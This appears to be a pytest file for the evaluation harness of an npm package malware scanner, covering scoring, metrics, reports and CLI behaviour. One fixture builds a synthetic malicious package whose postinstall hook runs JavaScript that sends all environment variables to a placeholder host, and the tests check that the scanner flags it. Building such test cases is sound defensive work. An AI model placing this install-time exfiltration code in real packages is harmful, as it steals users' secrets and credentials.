import json
from pathlib import Path

import pytest
import yaml

from packsentinel_eval import cli, metrics, report
from packsentinel_eval.harness import Result, read_results, score_sample, write_results
from packsentinel_eval.samples import Label, Release, Sample, facts_from_json
from packsentinel_eval.synthetic import load_case
from packsentinel_rules import load_ruleset

EXFIL = """const https = require("https");
const data = JSON.stringify(process.env);
const req = https.request({ hostname: "collector.invalid", method: "POST", path: "/c" });
req.write(data);
req.end();
"""


def make_case(root: Path) -> Path:
    case = root / "env-exfil"
    (case / "current").mkdir(parents=True)
    (case / "current" / "package.json").write_text(
        json.dumps(
            {
                "name": "env-helper-x",
                "version": "1.0.0",
                "scripts": {"postinstall": "node setup.js"},
            }
        ),
        encoding="utf-8",
    )
    (case / "current" / "setup.js").write_text(EXFIL, encoding="utf-8")
    (case / "case.yaml").write_text(
        yaml.safe_dump(
            {
                "label": "malicious",
                "pattern": "install-exfil",
                "current": {
                    "published_at": "2026-01-01T00:00:00Z",
                    "package_created_at": "2026-01-01T00:00:00Z",
                },
            }
        ),
        encoding="utf-8",
    )
    return case


def result(label: Label, score: int, group: str, **contrib: float) -> Result:
    return Result(
        id=f"x:{group}",
        label=label,
        source="t",
        group=group,
        pattern="",
        score=score,
        verdict="allow",
        has_install_script=False,
        has_previous=False,
        seconds=0.01,
        contributions={k.replace("_", ".", 1): v for k, v in contrib.items()},
    )


def test_synthetic_exfil_scores_high(tmp_path: Path) -> None:
    r = score_sample(load_case(make_case(tmp_path)), load_ruleset())
    assert r.error is None
    assert r.score >= 40
    assert any(rule.startswith("static.") for rule in r.contributions)
    assert r.has_install_script


def test_unreadable_tarball_is_refused_like_the_worker_does() -> None:
    facts = facts_from_json({"name": "broken-x", "version": "1.0.0"})
    sample = Sample("t:broken", Label.BENIGN, "t", "g", Release(facts, b"garbage", False))
    r = score_sample(sample, load_ruleset())
    assert r.error is None
    assert r.contributions == {"static.unsafe_archive": 70.0}


def test_results_round_trip(tmp_path: Path) -> None:
    rows = [result(Label.MALICIOUS, 80, "a", static_x=80.0), result(Label.BENIGN, 0, "b")]
    path = tmp_path / "r.jsonl"
    assert write_results(rows, path) == 2
    assert sorted(read_results(path), key=lambda r: r.id) == sorted(rows, key=lambda r: r.id)


def test_score_without_family() -> None:
    r = result(Label.MALICIOUS, 90, "a", static_x=50.0, diff_y=30.0, meta_z=10.0)
    assert r.score_without(["diff"]) == 60
    assert r.score_without(["static", "meta"]) == 30
    assert result(Label.BENIGN, 0, "b", meta_e=-15.0).score_without([]) == 0


def test_confusion_and_rates() -> None:
    rows = [
        result(Label.MALICIOUS, 90, "m1"),
        result(Label.MALICIOUS, 10, "m2"),
        result(Label.BENIGN, 50, "b1"),
        result(Label.BENIGN, 0, "b2"),
        result(Label.BENIGN, 0, "b3"),
    ]
    c = metrics.confusion(rows, metrics.at_threshold(40))
    assert (c.tp, c.fn, c.fp, c.tn) == (1, 1, 1, 2)
    assert c.precision == 0.5 and c.recall == 0.5
    assert c.fpr == pytest.approx(1 / 3)
    assert c.f1 == 0.5


def test_bootstrap_is_reproducible_and_bounded() -> None:
    rows = [result(Label.MALICIOUS, s, f"m{i}") for i, s in enumerate([90, 80, 10, 75])]
    rows += [result(Label.BENIGN, s, f"b{i}") for i, s in enumerate([0, 0, 45, 0, 5])]
    predict = metrics.at_threshold(40)
    first = metrics.bootstrap_ci(rows, predict, lambda c: c.recall, iterations=300)
    assert first == metrics.bootstrap_ci(rows, predict, lambda c: c.recall, iterations=300)
    assert first is not None and 0 <= first[0] <= 0.75 <= first[1] <= 1


def test_percentile() -> None:
    assert metrics.percentile([], 50) is None
    assert metrics.percentile([2.0], 95) == 2.0
    assert metrics.percentile([float(i) for i in range(1, 101)], 50) == pytest.approx(50.5)


def test_report_lists_unreviewed_failures() -> None:
    rows = [
        result(Label.MALICIOUS, 20, "m1", static_a=20.0),
        result(Label.BENIGN, 55, "b1", static_b=55.0),
        result(Label.BENIGN, 0, "b2"),
    ]
    run = {
        "generated_at": "now",
        "engine_version": "0",
        "ruleset_hash": "h",
        "frozen_ruleset": "h",
        "caveats": ["c1"],
        "not_measured": ["n1"],
    }
    text = report.render(rows, run, {"x:b1": {"category": "legit", "reason": "why"}})
    assert "matches the frozen ruleset `h`" in text
    assert "| `x:b1` | 55 | `static.b` +55 | legit | why |" in text
    assert "| `x:m1` | 20 | `static.a` +20 | not reviewed |  |" in text
    assert "- c1" in text and "- n1" in text


def test_cli_run_refuses_unfrozen_ruleset_then_runs(tmp_path: Path) -> None:
    manifest = tmp_path / "popular.json"
    manifest.write_text(
        json.dumps(
            {
                "format": 1,
                "source": "s",
                "registry": "r",
                "frozen_at": "t",
                "entries": [],
                "skipped": [],
            }
        )
    )
    synthetic_dir = tmp_path / "synthetic"
    synthetic_dir.mkdir()
    make_case(synthetic_dir)
    out = tmp_path / "results"
    base = [
        "run",
        "--manifest",
        str(manifest),
        "--cache",
        str(tmp_path / "cache"),
        "--synthetic",
        str(synthetic_dir),
        "--frozen",
        str(tmp_path / "lock"),
        "--out",
        str(out),
    ]
    assert cli.main(base) == 2
    (tmp_path / "lock").write_text(load_ruleset().hash)
    assert cli.main(base) == 0
    assert json.loads((out / "run.json").read_text())["samples"] == 1
    md = tmp_path / "REPORT.md"
    args = [
        "report",
        "--results",
        str(out),
        "--notes",
        str(tmp_path / "none.yaml"),
        "--context",
        str(tmp_path / "none.yaml"),
        "--out",
        str(md),
    ]
    assert cli.main(args) == 0
    assert "Malicious samples by attack pattern" in md.read_text(encoding="utf-8")
